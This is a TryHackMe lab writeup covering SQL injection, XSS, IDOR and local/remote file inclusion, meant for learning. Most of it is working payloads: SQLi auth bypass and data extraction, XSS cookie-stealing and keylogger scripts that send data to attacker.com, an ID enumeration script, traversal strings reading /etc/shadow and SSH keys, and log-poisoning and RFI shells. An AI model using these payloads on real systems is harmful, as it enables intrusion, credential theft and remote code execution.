# Writeup — Web Hacking Series (SQLi · XSS · IDOR · File Inclusion)

[![OWASP](https://img.shields.io/badge/Framework-OWASP_Top_10-black?style=flat-square)](https://owasp.org)
[![Rooms](https://img.shields.io/badge/Rooms_Covered-4-00FF41?style=flat-square)](.)
[![Difficulty](https://img.shields.io/badge/Difficulty-Easy_to_Medium-yellow?style=flat-square)](.)
[![Badge](https://img.shields.io/badge/Badge_Earned-Intro_to_Web_Hacking_(Rare_6.1%25)-blueviolet?style=flat-square)](.)

## Overview

This writeup covers four TryHackMe rooms from the **Introduction to Web Hacking** module — the series that earned the **Rare "Intro to Web Hacking" badge** (top 6.1% of users). Each room targets a distinct OWASP Top 10 vulnerability class.

| Room | Vulnerability | OWASP | Difficulty |
|------|--------------|-------|-----------|
| SQL Injection | Database query manipulation | A03:2021 | Medium |
| Intro to XSS | Client-side script injection | A03:2021 | Easy |
| IDOR | Broken object-level authorization | A01:2021 | Easy |
| File Inclusion | LFI / RFI / Path Traversal | A05:2021 | Medium |

---

## Room 1 — SQL Injection

### What is SQLi?

SQL Injection occurs when user-supplied input is embedded directly into a database query without sanitization. The attacker can break out of the intended query and inject their own SQL logic.

### Techniques Practiced

#### 1. In-Band SQLi — UNION Attack

```sql
-- Test for SQLi
' OR 1=1--
' OR '1'='1

-- Determine number of columns
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--   ← error: only 2 columns exist

-- Extract data via UNION
' UNION SELECT username, password FROM users--

-- Extract database metadata
' UNION SELECT table_name, null FROM information_schema.tables--
' UNION SELECT column_name, null FROM information_schema.columns WHERE table_name='users'--
```

#### 2. Blind SQLi — Boolean-Based

```sql
-- When no output is shown, infer data from true/false responses
-- True condition → page loads normally
' AND 1=1--

-- False condition → page behaves differently (error, empty, redirect)
' AND 1=2--

-- Extract data character by character
' AND SUBSTRING(username,1,1)='a'--
' AND SUBSTRING(username,1,1)='b'--   ← different response = 'b' confirmed
```

#### 3. Authentication Bypass

```sql
-- Login form bypass: username field
admin'--
' OR 1=1 LIMIT 1--

-- Bypasses the query: SELECT * FROM users WHERE username='$u' AND password='$p'
-- Becomes:           SELECT * FROM users WHERE username='admin'-- AND password='...'
-- The '--' comments out the password check entirely
```

### Key Takeaways
- Parameterized queries / prepared statements **completely prevent** SQLi
- Always test both `'` and `"` as string delimiters
- Use `sqlmap` to automate but understand manual techniques first

---

## Room 2 — Cross-Site Scripting (XSS)

### What is XSS?

XSS occurs when user input is reflected or stored in a web page without encoding, allowing attackers to inject and execute JavaScript in victims' browsers.

### Types Practiced

#### Reflected XSS

The payload is in the URL/request and reflected immediately in the response — not stored.

```javascript
// Basic test
<script>alert('XSS')</script>

// URL-based reflected XSS
http://target.com/search?q=<script>alert(1)</script>

// If angle brackets are filtered, try:
"><script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
```

#### Stored XSS

The payload persists in the database and executes for every user who views the content.

```javascript
// Inject in a comment/guestbook field
<script>alert('Stored XSS')</script>

// Session hijacking payload
<script>
  document.location='http://attacker.com/steal?cookie='+document.cookie;
</script>

// Keylogger payload
<script>
  document.onkeypress = function(e) {
    fetch('http://attacker.com/log?key='+e.key);
  }
</script>
```

#### DOM-Based XSS

The vulnerability exists in client-side JavaScript that processes user input.

```javascript
// Source: window.location.hash
// Sink: innerHTML
// Payload: http://target.com/page#<img src=x onerror=alert(1)>
```

### Filter Bypass Techniques

```javascript
// Case variation
<ScRiPt>alert(1)</ScRiPt>

// No script tag needed
<img src=x onerror=alert(1)>
<body onload=alert(1)>
<a href="javascript:alert(1)">click me</a>

// Unicode/HTML entity encoding
&lt;script&gt;  →  browser decodes to <script>
```

---

## Room 3 — IDOR (Insecure Direct Object Reference)

### What is IDOR?

IDOR occurs when an application uses user-controllable references (IDs, filenames, hashes) to access objects without verifying the requesting user has authorization.

### Techniques Practiced

#### Numeric ID Manipulation

```
# Access your own profile
GET /profile?id=1337

# Access another user's profile — just change the ID
GET /profile?id=1000
GET /profile?id=1001
GET /profile?id=1
```

#### Encoded/Hashed References

```bash
# Base64-encoded ID
GET /file?id=dXNlcl8xMDAK   ← decode: "user_100"

# Decode, modify, re-encode:
echo "user_101" | base64   → dXNlcl8xMDEK

# MD5-hashed reference
GET /file?id=0cc175b9c0f1b6...  ← MD5 of "a"
# Generate MD5 of different values to enumerate
```

#### Parameter Tampering in Forms

```html
<!-- Hidden form fields are editable in the browser -->
<input type="hidden" name="user_id" value="1337">

<!-- Change value using browser DevTools → intercept with Burp Suite -->
```

### Enumeration Script Concept

```python
import requests

cookies = {'session': 'your_session_token'}
for user_id in range(1, 100):
    r = requests.get(f'http://target/api/user/{user_id}', cookies=cookies)
    if r.status_code == 200:
        print(f"[+] User {user_id}: {r.json()}")
```

---

## Room 4 — File Inclusion (LFI / RFI)

### What is File Inclusion?

Occurs when user input controls which file a PHP function includes — `include()`, `require()`, `include_once()`. Without validation, attackers can read arbitrary files or execute remote code.

### Local File Inclusion (LFI)

#### Basic LFI

```
# Vulnerable parameter
http://target.com/page?file=contact.php

# Read /etc/passwd
http://target.com/page?file=../../../../etc/passwd
```

#### Directory Traversal

```
../../../etc/passwd
..%2F..%2F..%2Fetc%2Fpasswd     ← URL encoded
....//....//....//etc/passwd     ← double encoding
%2e%2e%2f%2e%2e%2f               ← full URL encoding
```

#### LFI → RCE via Log Poisoning

```bash
# Step 1: Inject PHP code into Apache access log via User-Agent
curl -A "<?php system(\$_GET['cmd']); ?>" http://target.com/

# Step 2: Include the log file to execute the injected code
http://target.com/page?file=../../../../var/log/apache2/access.log&cmd=id

# Output:
uid=33(www-data) gid=33(www-data)
```

#### LFI — Read SSH Keys, Config Files

```
/etc/passwd
/etc/shadow   (if readable)
/home/user/.ssh/id_rsa
/var/www/html/config.php
```

### Remote File Inclusion (RFI)

```bash
# Requires allow_url_include = On in php.ini (rare in modern installs)
# Host a malicious PHP file on your server
python3 -m http.server 8000

# Trigger RFI
http://target.com/page?file=http://attacker.com/shell.php
```

---

## Combined Findings — OWASP Top 10 Coverage

| Vulnerability | OWASP 2021 | Real-World Impact |
|---|---|---|
| SQL Injection | A03 — Injection | Database dump, authentication bypass, data destruction |
| Stored XSS | A03 — Injection | Session hijacking, credential theft, malware distribution |
| IDOR | A01 — Broken Access Control | Unauthorized data access, PII exposure, account takeover |
| LFI/RFI | A05 — Security Misconfiguration | Sensitive file disclosure, remote code execution |

---

## Key Takeaways

- These four vulnerability classes appear in **real-world bug bounty programs daily**
- SQLi and XSS remain the most common critical findings in penetration tests
- IDOR is often underestimated — a simple ID change can expose thousands of records
- LFI log poisoning is a classic escalation from "read files" to "execute code"
- Manual testing with Burp Suite is essential — automated scanners miss logic-based flaws

---

🌐 [Portfolio](https://ltrujillo96.github.io) · ⚠️ *Educational purposes only — TryHackMe controlled environment*
